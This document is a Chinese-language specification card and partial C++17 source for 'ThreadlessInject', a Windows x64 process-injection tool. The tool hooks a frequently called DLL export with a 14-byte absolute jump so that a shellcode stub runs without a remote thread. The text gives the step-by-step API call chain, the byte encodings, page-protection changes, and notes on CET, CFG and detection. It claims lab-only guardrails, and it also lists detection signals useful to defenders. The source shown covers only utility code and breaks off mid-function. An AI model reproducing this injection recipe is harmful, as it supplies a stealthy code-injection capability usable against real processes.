# ThreadlessInject 无远程线程注入（R-C2X-26）
语言/运行时：C++17（MSVC x64；仅 Windows SDK） ｜ 平台与架构：Windows 10/11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权隔离靶场、自有测试虚拟机或自建测试进程；目标须为同架构且已加载自建 `--lab-dir` 内测试 DLL 的进程，具备 `PROCESS_QUERY_INFORMATION`、`PROCESS_QUERY_LIMITED_INFORMATION`、`PROCESS_VM_READ`、`PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION` 权限，目标非 PPL/受保护进程；不申请 `PROCESS_CREATE_THREAD`，不创建远程线程 ｜ 动作：`VirtualAllocEx → WriteProcessMemory` 写自备无害测试桩与标记前导 → 枚举目标模块与导出表定位高频导出函数 → `VirtualProtectEx(PAGE_EXECUTE_READWRITE)` 改写模块 `.text` 页保护 → 写入 14 字节 x64 绝对跳转并 `FlushInstructionCache` → 等待目标自然调用导出函数 → 恢复原字节与原保护并清理远程内存 ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-26 的完整可编译 C++17 单文件实现，源文件保存为 `ThreadlessInject.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 头文件与 `kernel32.lib`。程序读取 `<SHELLCODE_FILE>` 的自备无害位置无关测试桩，定位自建测试进程内已加载的自建测试 DLL 的高频导出函数，把函数入口覆写为指向远程可执行内存的无条件跳转，不创建远程线程、不改线程上下文、不排队 APC，而是等待目标自身控制流调用该导出函数时进入测试桩。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并；日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节；写法与注释密度按 [写作规范](../../../../../项目文档/写作规范.md)。`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，配置 JSON 上限 1 MiB，路径上限 260 字符。

安全边界与输入约定：

- 仅在已授权隔离靶场、自有测试虚拟机或自建测试进程上运行，禁止对系统关键进程（`System`/PID 4、`csrss.exe`、`smss.exe`、`wininit.exe`、`services.exe`、`winlogon.exe`、`lsass.exe`、`svchost.exe`、`explorer.exe`、`dwm.exe`）与任何第三方/生产进程运行；源码内置进程名、系统目录与靶场目录护栏，拒绝不在自建靶场目录内的模块。
- 目标侧由使用者自备两个自建文件（本卡不生成也不提交二进制）：一个 x64 测试 DLL（默认名 `cskf_lab_target.dll`，置于 `--lab-dir` 默认 `./lab` 下），导出一个被稳定调用的函数（默认 `lab_tick`），其入口前 14 字节须由完整指令组成且不含已有跳转；一个自建测试 EXE，以同架构加载该 DLL 并以固定周期（如 100 ms）主动调用 `lab_tick`。目标函数必须被稳定调用，否则注入窗口不会触发，程序按超时恢复原字节退出 2。
- `<SHELLCODE_FILE>` 只放自备无害位置无关测试桩（例如 3 字节 `31 C0 C3`，`xor eax,eax; ret`；或 1 字节 `C3`），须保持寄存器与标志位除 `eax` 外不变、以 `ret` 返回、不释放自身所在内存、不终止进程。不提交二进制。
- 执行动作前必须显式给 `--lab-ack`；`--selftest` 只做配置合并与文件读取，`--help` 只打印用法，两者不打开进程、不改写内存。
- 实测门槛：本卡未做实机注入、未采集 Sysmon/EDR 事件，证据状态为「文档核对」；所有事件字段名、规则命中与缓解策略返回码需在隔离靶场按 D15/D16 核对后回填。

## 调用链关键约定与易错点

调用链：`OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION) 取镜像路径与架构校验 → OpenProcess(0x1438) → CreateToolhelp32Snapshot(TH32CS_SNAPMODULE) 枚举目标模块 → ReadProcessMemory 解析远程 PE 头与导出表定位目标导出入口 → 核对远程入口 14 字节与磁盘 DLL 一致 → VirtualAllocEx(PAGE_READWRITE) + WriteProcessMemory 写标记前导与 shellcode → VirtualProtectEx(PAGE_EXECUTE_READ) → 记录原 14 字节 → VirtualProtectEx(模块 .text 页, PAGE_EXECUTE_READWRITE) → WriteProcessMemory 写 14 字节绝对跳转 → FlushInstructionCache → 恢复模块页原保护 → 轮询远程标记等待目标自然调用 → 恢复入口原 14 字节与原保护 → 清理远程内存与句柄`。全程不调用 `CreateRemoteThread`、`NtCreateThreadEx`、`QueueUserAPC`、`SetThreadContext`。

易错点逐项：

1. **x64 绝对跳转必须是 14 字节 `FF 25 00 00 00 00 <8字节地址>`**：该编码是 `jmp qword ptr [rip+0]`，后随 8 字节小端绝对目标地址，共 14 字节，不依赖当前 RIP 与目标的相对距离，不修改任何通用寄存器。不能用 x86 常见的 5 字节相对跳转 `E9 <rel32>`：x64 的 `E9` 仍是 RIP 相对、位移仅有符号 32 位（有效范围约 ±2 GiB），而 `VirtualAllocEx` 返回的私有内存基址与模块 `.text` 之间没有任何 ±2 GiB 的保证，跨开时相对位移无法编码；同时 5 字节补丁也不足以覆盖多数 x64 函数前导的完整指令。替代构造 `48 B8 <imm64>; FF E0`（`mov rax, imm64; jmp rax`，12 字节）虽可达全 64 位地址，但会破坏 `rax`（Win64 下是导出函数返回值寄存器），必须额外保存/恢复；`push imm32; ret` 只支持 32 位立即数，同样不可达任意 64 位地址。本卡采用 14 字节 `FF 25` 形式，并在打补丁前核对磁盘 DLL 对应偏移的 14 字节，避免把原指令从中间截断（自建测试导出负责保证前导 14 字节指令对齐）。
2. **前导桩与 CET IBT**：`VirtualAllocEx` 分配的区域先 `PAGE_READWRITE`、写入后改 `PAGE_EXECUTE_READ`（W^X），区域布局为 `+0` 4 字节零标记、`+16` 22 字节前导桩、其后为 `<SHELLCODE_FILE>` 字节。前导桩以 `F3 0F 1E FA`（`endbr64`）开头，供启用 CET Indirect Branch Tracking 的目标作为间接跳转合法落点（不支持 CET 的 CPU 视为 NOP）；随后 `push rax; mov rax, imm64(<标记地址>); mov dword ptr [rax], 1; pop rax`，仅写标记、不改 `rax` 与标志位，再落入用户测试桩。入口跳转指向 `+16`，标记位于 `+0`，使注入器可用只读的 `ReadProcessMemory` 判读触发，而无需在测试桩内写特定特征。
3. **VirtualProtectEx 改模块 `.text` 页保护与 FlushInstructionCache**：`VirtualProtectEx` 按系统页（通常 4 KiB）生效，`lpflOldProtect` 只返回区域第一页的旧保护。14 字节跳转可能跨页，因此按 `entry & ~(pageSize-1)` 起算并把末字节所在页一并纳入，得到页对齐长度；先确认旧保护含执行位（正常 `.text` 为 `PAGE_EXECUTE_READ` = `0x20`），再改 `PAGE_EXECUTE_READWRITE`（`0x40`），写入跳转后必须调用 `FlushInstructionCache(hProcess, pageStart, pageLen)`，否则 CPU 可能继续执行旧指令缓存。随后立刻把页保护恢复为旧值，把 RWX 窗口压到最短；恢复原 14 字节时再次临时改 `PAGE_READWRITE`、写回、刷新、恢复旧保护。`FlushInstructionCache` 失败只记 WARN 并继续，需在靶场复核。
4. **保存并恢复被覆盖的原始字节**：打补丁前用 `ReadProcessMemory` 读回入口 14 字节，与磁盘 DLL 的 `PointerToRawData + (funcRVA - VirtualAddress)` 处 14 字节逐字节比对，不一致即拒绝（说明已有钩子、热补丁或取错模块）；同时拒绝入口已是 `FF 25`、`E9`、`EB` 的情况。原字节与原保护由 `PatchGuard` 持有，任何中途失败或超时未触发路径都会尝试恢复；一旦观测到触发标记，说明已有调用进入补丁区，恢复仅改写入口、不释放仍可能被在途调用引用的远程内存（默认保留至自建测试进程退出，显式 `--free-alloc` 才在静置期后释放）。
5. **导出函数地址解析与目标模块枚举**：`CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, pid)` 枚举 `MODULEENTRY32W`，按 `szModule` 匹配 `--module` 且强制 `szExePath` 位于 `--lab-dir` 下，禁止 `System32`/`SysWOW64`/`WinSxS`。随后从远程模块基址读 `IMAGE_DOS_HEADER`、`IMAGE_NT_HEADERS64`、`IMAGE_EXPORT_DIRECTORY`、`AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions`，按名称求序号再求函数 RVA；拒绝 RVA 为 0、落入导出目录区间（转发导出）以及不落在 `.text` 可用范围（`min(SizeOfRawData, VirtualSize)` 且剩余 ≥14 字节）的导出。全程用分页读取，避免跨页 `ReadProcessMemory` 短读；对函数名称字符串逐字节读取到 NUL 或 255 字节上限。
6. **为什么要选高频调用导出函数与触发等待判读**：本技术不产生任何新线程或 APC，执行时机完全由目标自身决定；只有目标稳定调用该导出函数，补丁才会命中。因此靶场目标须周期性调用自建导出（例如每 100 ms 一次），等待窗口 `--wait-ms`（100–600000 ms，默认 5000）需明显大于调用周期。判读依据是远程标记由 0 变非 0：标记置位证明入口跳转被执行且前导桩已运行，但只代表测试桩开始执行，不代表已 `ret` 返回；`--settle-ms`（默认 200）给出静置期以降低在途调用风险，仍不能给出绝对保证。等待期间目标进程退出记 `E_INTERNAL` 且不尝试恢复；超时未触发则恢复原字节并退出 2（`E_TIMEOUT`），判读为「目标函数未在窗口内被调用」而非「载荷执行失败」。
7. **CFG/CET/签名与模块哈希校验的影响**：CFG 校验间接调用点目标位图，入口跳转本身的调用目标仍是合法导出地址，但函数体内 `FF 25` 属间接跳转，CET IBT 要求落点 `endbr64`（前导桩已容纳），CET Shadow Stack 校验 `ret` 返回地址，测试桩返回到原导出调用者时返回地址未被改动，通常不触发影子栈异常；ACG（`ProcessDynamicCodePolicy`）禁止修改现有可执行代码，HVCI/VBS 内存完整性会拒绝或阻断 `.text` 页改 RWX，具体返回码与异常形态未实测。Authenticode 与 Sysmon 7 `ImageLoaded` 的 `Hashes` 读的是磁盘文件，磁盘 DLL 未改，签名仍显示有效；但内存中 `.text` 与导出入口 14 字节已经与磁盘不同，「已加载模块代码页哈希 ≠ 磁盘文件哈希」及「导出入口前 14 字节 ≠ 磁盘副本」是核心检测信号，不能把「目标未崩溃」当作「未被检测」。

## 配置、占位符与日志

占位符按 D02 第 2 节与第 6 节四层注入，本卡只使用 D02 已登记的 `<TARGET_PID>`、`<SHELLCODE_FILE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>`，不新增占位符。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32；本卡默认 `0`（未设置目标，动作阶段必填，避免误注入示例 PID 1234）；拒绝 0、4、当前进程 PID | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 自建同架构测试进程 PID |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害位置无关测试桩文件 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT` | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置，≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

合并优先级：`命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏`。显式 `--config` 或 `CSKF_CONFIG` 指定的配置文件不存在或不可读退出 1（`E_ARG`）；默认 `./cskf.json` 不存在时跳过文件层；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象退出 3（`E_JSON`）；字段类型不符或环境变量数值非法退出 3（`E_VERIFY`）；命令行参数非法退出 1（`E_ARG`）。示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid`；`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`），`--pid abc` 退出 1（`E_ARG`）。编译宏示例（cmd.exe）：`cl /nologo /EHsc /std:c++17 /utf-8 /DCSKF_TARGET_PID_DEFAULT=4321 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" ThreadlessInject.cpp kernel32.lib`；宏值仅作隔离靶场默认，不含真实地址与凭据。

本卡自有程序选项（不是 D02 占位符，只从命令行读取）：`--module 名称`（自建测试 DLL 文件名，默认 `cskf_lab_target.dll`）、`--export 名称`（被稳定调用的导出名，默认 `lab_tick`）、`--lab-dir 路径`（自建靶场目录，默认 `./lab`，模块路径必须位于其下）、`--wait-ms 100..600000`（默认 `5000`）、`--settle-ms 0..60000`（触发后静置毫秒，默认 `200`）、`--free-alloc`（触发并恢复后释放远程内存；默认保留，避免释放仍在途调用引用的页）、`--lab-ack`（执行动作前必须显式确认靶场授权，`--selftest` 不需要）、`--selftest`（只校验配置、读取并校验测试桩，不打开进程）、`--help`（打印用法退出 0）。

隔离靶场用的 `cskf.json` 示例（仅本卡字段，目标 PID 与测试桩路径按实际自建进程填写）：

```json
{
  "target_pid": 4321,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场临时目录使用；不含真实令牌、凭据与主机信息，测试后删除，不提交入库；`target_pid` 为十进制整数，非 ASCII 路径建议经 JSON 提供，程序以 `wmain` 与 UTF-8 解码读写。
检测/噪声：读取配置本身不产生目标侧改动；配置内容不写入日志，未知字段只记一次计数告警 `config.unknown`，不打印字段值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `threadless`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`selftest.ok`、`target.check`、`arch.fail`、`module.found`、`export.resolve`、`export.verify`、`staging.ok`、`protect.ok`、`protect.fail`、`write.ok`、`write.fail`、`flush.warn`、`patch.ok`、`trigger.hit`、`trigger.target_exit`、`restore.ok`、`restore.fail`、`alloc.kept`、`alloc.freed`、`fatal`。

虚构的 `stderr` 日志示例（时间戳、PID 与地址为示意值，不是实测输出；不含载荷内容）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"threadless","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=4321 wait_ms=5000 log_level=INFO"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"threadless","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded","bytes":3}
{"ts":"2026-12-22T08:00:00.155Z","level":"INFO","component":"threadless","event":"export.resolve","session_id":"","task_id":"","rc":0,"msg":"export resolved: rva=0x1010 entry=0x7ff600001010"}
{"ts":"2026-12-22T08:00:00.170Z","level":"INFO","component":"threadless","event":"patch.ok","session_id":"","task_id":"","rc":0,"msg":"14-byte absolute jmp installed and module page protection restored"}
{"ts":"2026-12-22T08:00:00.280Z","level":"INFO","component":"threadless","event":"trigger.hit","session_id":"","task_id":"","rc":0,"msg":"natural export call observed via remote marker"}
{"ts":"2026-12-22T08:00:00.481Z","level":"INFO","component":"threadless","event":"restore.ok","session_id":"","task_id":"","rc":0,"msg":"original 14 bytes and page protection restored"}
```
条件：日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；不含 shellcode 字节与凭据，但 `msg` 含测试 PID、导出 RVA 与地址，属于本机操作留痕。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 触发、恢复与清理完成；`--help`；`--selftest` 成功 |
| 1 | `E_ARG` | 未知参数或缺值、数值参数越界、`--pid 0/4/当前 PID`、缺少 `--lab-ack`、目标为系统关键进程、路径为空或超 260 字符、模块/导出名非法、显式 `--config` 不存在或不可读、`<SHELLCODE_FILE>` 不存在（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` | 文件 I/O 错误、`VirtualAllocEx`/`VirtualProtectEx`/`WriteProcessMemory`/`ReadProcessMemory`/`FlushInstructionCache` 非权限错误、目标进程在等待期退出、恢复原字节失败、意外异常 |
| 2 | `E_TIMEOUT` | `--wait-ms` 内未观测到目标自然调用导出函数（已恢复原字节并释放远程内存） |
| 3 | `E_JSON` | JSON 配置为空、超 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层不是对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | `CSKF_TARGET_PID` 非十进制整数、JSON 字段类型不符、测试桩为空或超 16 MiB、目标为 WOW64、模块不在 `--lab-dir` 下、导出不存在或为转发导出、导出不在 `.text` 可用范围或剩余不足 14 字节、远程入口 14 字节与磁盘不符或已有跳转、`.text` 原保护不可执行 |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程）、`IsWow64Process2` 或内存 API 返回拒绝访问、测试桩或配置文件读取被拒 |

下面给出完整自包含单文件源码，保存为 `ThreadlessInject.cpp`，不依赖自定义头文件，可直接用 MSVC x64 编译。

```cpp
// ThreadlessInject.cpp (R-C2X-26)：无远程线程注入的自包含 C++17 实现。
// 输入：命令行/CSKF_*/cskf.json/编译宏合并的 <TARGET_PID> 与 <SHELLCODE_FILE>；
//       目标侧自备 --lab-dir 目录内由 --module 指定的自建 DLL 与周期调用 --export 的自建 x64 EXE。
// 输出：stderr 上的 D02 JSON Lines 日志与退出码 0-4；只改目标内存，不写磁盘。
// 依赖：Windows SDK 10.0.22621、kernel32.lib；禁止对系统或第三方进程使用。
#define UNICODE
#define _UNICODE
#define WIN32_LEAN_AND_MEAN
#define _WIN32_WINNT 0x0A00
#include <windows.h>
#include <winnt.h>
#include <wow64apiset.h>
#include <tlhelp32.h>
#include <cstdio>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <cwctype>
#include <algorithm>
#include <map>
#include <string>
#include <vector>
// D02 第 6 节编译期默认宏：仅隔离靶场默认，不含真实地址、凭据与密钥。
// CSKF_TARGET_PID_DEFAULT=0 表示不设默认目标，动作阶段必须由上层显式提供。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 0
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
static const char* kComp = "threadless";
static int gRank = 1; // 0=DEBUG,1=INFO,2=WARN,3=ERROR；低于阈值不输出。
// ------------------------------ 日志与错误码 ------------------------------
static std::string jesc(const std::string& s) { // 转义 JSON 字符串，保持单行 JSON Lines
    std::string o; o.reserve(s.size() + 16);
    for (unsigned char c : s) {
        if (c == '"') o += "\\\""; else if (c == '\\') o += "\\\\";
        else if (c == '\n') o += "\\n"; else if (c == '\r') o += "\\r";
        else if (c == '\t') o += "\\t";
        else if (c < 0x20) { char b[8]; std::snprintf(b, sizeof b, "\\u%04x", (unsigned)c); o += b; }
        else o.push_back((char)c);
    }
    return o;
}
static std::string utc() { // D02 第 4.1 节：RFC 3339 UTC 毫秒，必须带 Z
    FILETIME ft; GetSystemTimeAsFileTime(&ft);
    ULARGE_INTEGER u; u.LowPart = ft.dwLowDateTime; u.HighPart = ft.dwHighDateTime;
    unsigned long long ms = ((unsigned long long)u.QuadPart - 116444736000000000ULL) / 10000ULL;
    unsigned long long sec = ms / 1000ULL, days = sec / 86400ULL, sod = sec % 86400ULL;
    long long z = (long long)days - 719468, era = (z >= 0 ? z : z - 146096) / 146097;
    unsigned long long doe = (unsigned long long)(z - era * 146097);
    unsigned long long yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    long long y = (long long)yoe + era * 400;
    unsigned long long doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    unsigned long long mp = (5 * doy + 2) / 153;
    unsigned long long d = doy - (153 * mp + 2) / 5 + 1, m = mp + (mp < 10 ? 3 : -9);
    y += (m <= 2);
    char b[48];
    std::snprintf(b, sizeof b, "%04lld-%02llu-%02lluT%02u:%02u:%02u.%03uZ",
                  y, m, d, (unsigned)(sod / 3600), (unsigned)((sod % 3600) / 60),
                  (unsigned)(sod % 60), (unsigned)(ms % 1000ULL));
    return b;
}
// 固定字段每行必出；err/bytes/duration_ms 不适用时省略，不写 null。
static void log_line(const char* lv, int rank, const char* ev, int rc,
                     const std::string& msg, const std::string& err = "",
                     long long bytes = -1) {
    if (rank < gRank) return;
    std::string s = "{\"ts\":\"" + utc() + "\",\"level\":\"" + lv +
        "\",\"component\":\"" + kComp + "\",\"event\":\"" + ev +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jesc(msg) + "\"";
    if (!err.empty()) s += ",\"err\":\"" + jesc(err) + "\"";
    if (bytes >= 0) s += ",\"bytes\":" + std::to_string(bytes);
    s += "}\n";
    fputs(s.c_str(), stderr); fflush(stderr);
}
static void log_fail(int rc, const char* code, const char* ev,
                     const std::string& msg, DWORD gle = 0) {
    char b[64];
    if (gle) std::snprintf(b, sizeof b, "%s: GetLastError=%lu", code, (unsigned long)gle);
    log_line("ERROR", 3, ev, rc, msg, gle ? b : code);
}
static void log_win(const char* ev, DWORD e, const char* api) {
    int rc = (e == ERROR_ACCESS_DENIED || e == ERROR_PRIVILEGE_NOT_HELD) ? 4 : 2;
    char b[96];
    std::snprintf(b, sizeof b, "%s: %s failed, GetLastError=%lu",
                  rc == 4 ? "E_PERM" : "E_INTERNAL", api, (unsigned long)e);
    log_line("ERROR", 3, ev, rc, std::string(api) + " failed", b);
}
// ------------------------------ 编码与文件 ------------------------------
static bool valid_utf8(const std::string& s) { // 拒绝非法前导、越界续字节、代理码点编码
    size_t i = 0, n = s.size();
    while (i < n) {
        unsigned char c = (unsigned char)s[i];
        if (c < 0x80) { i++; continue; }
        size_t k = (c >= 0xC2 && c <= 0xDF) ? 2 : (c >= 0xE0 && c <= 0xEF) ? 3 :
                   (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
        if (!k || i + k > n) return false;
        for (size_t j = 1; j < k; j++) if (((unsigned char)s[i + j] & 0xC0) != 0x80) return false;
        if (k == 3 && c == 0xE0 && (unsigned char)s[i + 1] < 0xA0) return false;
        if (k == 3 && c == 0xED && (unsigned char)s[i + 1] >= 0xA0) return false;
        if (k == 4 && c == 0xF0 && (unsigned char)s[i + 1] < 0x90) return false;
        if (k == 4 && c == 0xF4 && (unsigned char)s[i + 1] >= 0x90) return false;
        i += k;
    }
    return true;
}
static std::wstring u8w(const std::string& s) {
    if (s.empty()) return std::wstring();
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), nullptr, 0);
    if (n <= 0) return std::wstring();
    std::wstring w((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), &w[0], n);
    return w;
}
static std::string w8u(const std::wstring& w) {
    if (w.empty()) return std::string();
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return std::string();
    std::string s((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), &s[0], n, nullptr, nullptr);
    return s;
}
// 读文件全部字节；超 max_bytes 返回 ERROR_FILE_INVALID，空文件返回成功且向量为空。
static bool read_file(const std::wstring& path, size_t max_bytes, std::vector<uint8_t>& out, DWORD& err) {
    out.clear();
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) { err = GetLastError(); return false; }
    LARGE_INTEGER sz;
    if (!GetFileSizeEx(h, &sz) || (unsigned long long)sz.QuadPart > max_bytes) {
        err = ERROR_FILE_INVALID; CloseHandle(h); return false;
    }
    size_t n = (size_t)sz.QuadPart;
    if (n == 0) { err = 0; CloseHandle(h); return true; }
    out.resize(n);
    DWORD got = 0;
    BOOL ok = ReadFile(h, out.data(), (DWORD)n, &got, nullptr);
    err = ok ? 0 : GetLastError();
    CloseHandle(h);
    if (!ok || got != n) { err = err ? err : ERROR_READ_FAULT; return false; }
    return true;
}
// ------------------------------ 严格 JSON 对象解析 ------------------------------
// 无第三方库；拒绝 BOM、非 UTF-8、重复键、语法错误与顶层对象后的多余内容。
struct JVal { int type = 4; std::string s; }; // 0=str,1=num,2=bool,3=null,4=obj/arr(仅校验)
struct JP {
    const std::string& t; size_t i = 0; std::string err;
    explicit JP(const std::string& s) : t(s) {}
    void ws() { while (i < t.size() && (t[i] == ' ' || t[i] == '\t' || t[i] == '\r' || t[i] == '\n')) i++; }
    bool hex4(unsigned& v) {
        if (i + 4 > t.size()) { err = "truncated \\u"; return false; }
        v = 0;
        for (int k = 0; k < 4; k++) {
            char h = t[i++]; v <<= 4;
            if (h >= '0' && h <= '9') v |= (unsigned)(h - '0');
            else if (h >= 'a' && h <= 'f') v |= (unsigned)(h - 'a' + 10);
            else if (h >= 'A' && h <= 'F') v |= (unsigned)(h - 'A' + 10);
            else { err = "bad \\u"; return false; }
        }
        return true;
    }
    bool str(std::string& o) {
        if (i >= t.size() || t[i] != '"') { err = "expected string"; return false; }
        i++; o.clear();
        while (i < t.size()) {
            unsigned char c = (unsigned char)t[i++];
            if (c == '"') return true;
            if (c < 0x20) { err = "unescaped control char"; return false; }
            if (c != '\\') { o.push_back((char)c); continue; }
            if (i >= t.size()) { err = "truncated escape"; return false; }
            char e = t[i++];
            if (e == '"' || e == '\\' || e == '/') o.push_back(e);
            else if (e == 'b') o.push_back('\b'); else if (e == 'f') o.push_back('\f');
            else if (e == 'n') o.push_back('\n'); else if (e == 'r') o.push_back('\r');
            else if (e == 't') o.push_back('\t');
            else if (e == 'u') {
                unsigned cp = 0;
                if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF && i + 6 <= t.size() && t[i] == '\\' && t[i + 1] == 'u') {
                    i += 2; unsigned lo = 0;
                    if (!hex4(lo)) return false;
                    if (lo >= 0xDC00 && lo <= 0xDFFF) cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                }
                if (cp < 0x80) o.push_back((char)cp);
                else if (cp < 0x800) { o.push_back((char)(0xC0 | (cp >> 6))); o.push_back((char)(0x80 | (cp & 63))); }
                else if (cp < 0x10000) { o.push_back((char)(0xE0 | (cp >> 12))); o.push_back((char)(0x80 | ((cp >> 6) & 63))); o.push_back((char)(0x80 | (cp & 63))); }
                else { o.push_back((char)(0xF0 | (cp >> 18))); o.push_back((char)(0x80 | ((cp >> 12) & 63))); o.push_back((char)(0x80 | ((cp >> 6) & 63))); o.push_back((char)(0x80 | (cp & 63))); }
            } else { err = "bad escape"; return false; }
        }
        err = "unterminated string"; return false;
    }
    bool num() { // RFC 8259 数字语法
        size_t st = i;
        err = "bad number";
        if (i < t.size() && t[i] == '-') i++;
        if (i >= t.size()) return false;
        if (t[i] == '0') i++;
        else if (t[i] >= '1' && t[i] <= '9') { while (i < t.size() && t[i] >= '0' && t[i] <= '9') i++; }
        else return false;
        if (i < t.size() && t[i] == '.') {
            i++; if (i >= t.size() || t[i] < '0' || t[i] > '9') return false;
            while (i < t.size() && t[i] >= '0' && t[i] <= '9') i++;
        }
        if (i < t.size() && (t[i] == 'e' || t[i] == 'E')) {
            i++; if (i < t.size() && (t[i] == '+' || t[i] == '-')) i++;
            if (i >= t.size() || t[i] < '0' || t[i] > '9') return false;
            while (i < t.size() && t[i] >= '0' && t[i] <= '9') i++;
        }
        err.clear(); return i > st;
    }
    bool val(int d) { // 仅校验嵌套对象/数组的语法，不解析其值
        if (d > 32) { err = "nesting too deep"; return false; }
        ws(); if (i >= t.size()) { err = "unexpected end"; return false; }
        char c = t[i]; std::string s;
        if (c == '"') return str(s);
        if (c == '-' || (c >= '0' && c <= '9')) return num();
        if (t.compare(i, 4, "true") == 0) { i += 4; return true; }
        if (t.compare(i, 5, "false") == 0) { i += 5; return true; }
        if (t.compare(i, 4, "null") == 0) { i += 4; return true; }
        if (c == '{' || c == '[') {
            char cl = (c == '{') ? '}' : ']'; i++; ws();
            if (i < t.size() && t[i] == cl) { i++; return true; }
            while (true) {
                ws();
                if (c == '{') {
                    if (!str(s)) return false;
                    ws(); if (i >= t.size() || t[i] != ':') { err = "expected ':'"; return false; }
                    i++;
                }
                if (!val(d + 1)) return false;
                ws(); if (i >= t.size()) { err = "unterminated container"; return false; }
                if (t[i] == ',') { i++; continue; }
                if (t[i] == cl) { i++; return true; }
                err = "expected ',' or close"; return false;
            }
        }
        err = "bad JSON value"; return false;
    }
};
static bool parse_json_object(const std::string& txt, std::map<std::string, JVal>& out, std::string& err) {
    out.clear();
    if (txt.size() >= 3 && (unsigned char)txt[0] == 0xEF &&
        (unsigned char)txt[1] == 0xBB && (unsigned char)txt[2] == 0xBF) { err = "UTF-8 BOM"; return false; }
    if (!valid_utf8(txt)) { err = "invalid UTF-8"; return false; }
    JP p(txt); p.ws();
